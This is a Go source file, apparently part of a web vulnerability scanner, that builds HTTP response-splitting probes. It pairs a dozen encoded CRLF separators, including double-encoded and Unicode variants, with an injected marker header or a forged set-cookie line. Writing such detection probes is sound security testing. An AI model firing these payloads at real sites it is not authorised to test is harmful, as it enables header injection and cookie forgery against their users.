package payload

import (
	"crypto/rand"
	"encoding/hex"
)

func token() string {
	buffer := make([]byte, 5)
	if _, err := rand.Read(buffer); err != nil {
		return "00000000"
	}
	return hex.EncodeToString(buffer)
}

type Probe struct {
	Header  string
	Value   string
	Encoded string
}

func Probes() []Probe {
	mark := token()
	header := "x-splice-" + mark
	value := "spliced" + mark
	separators := []string{
		"%0d%0a",
		"%0D%0A",
		"%0d%0a%20",
		"%23%0d%0a",
		"%3f%0d%0a",
		"%0a",
		"%0d",
		"%09%0d%0a",
		"%e5%98%8a%e5%98%8d",
		"%250d%250a",
		"%25250d%25250a",
		"%u000d%u000a",
	}
	injected := header + "%3a%20" + value
	var out []Probe
	for _, separator := range separators {
		out = append(out, Probe{Header: header, Value: value, Encoded: separator + injected})
	}
	cookieHeader := "set-cookie"
	cookieValue := "splice" + mark + "=1"
	for _, separator := range separators {
		out = append(out, Probe{Header: cookieHeader, Value: "splice" + mark, Encoded: separator + "set-cookie%3a%20" + cookieValue})
	}
	return out
}
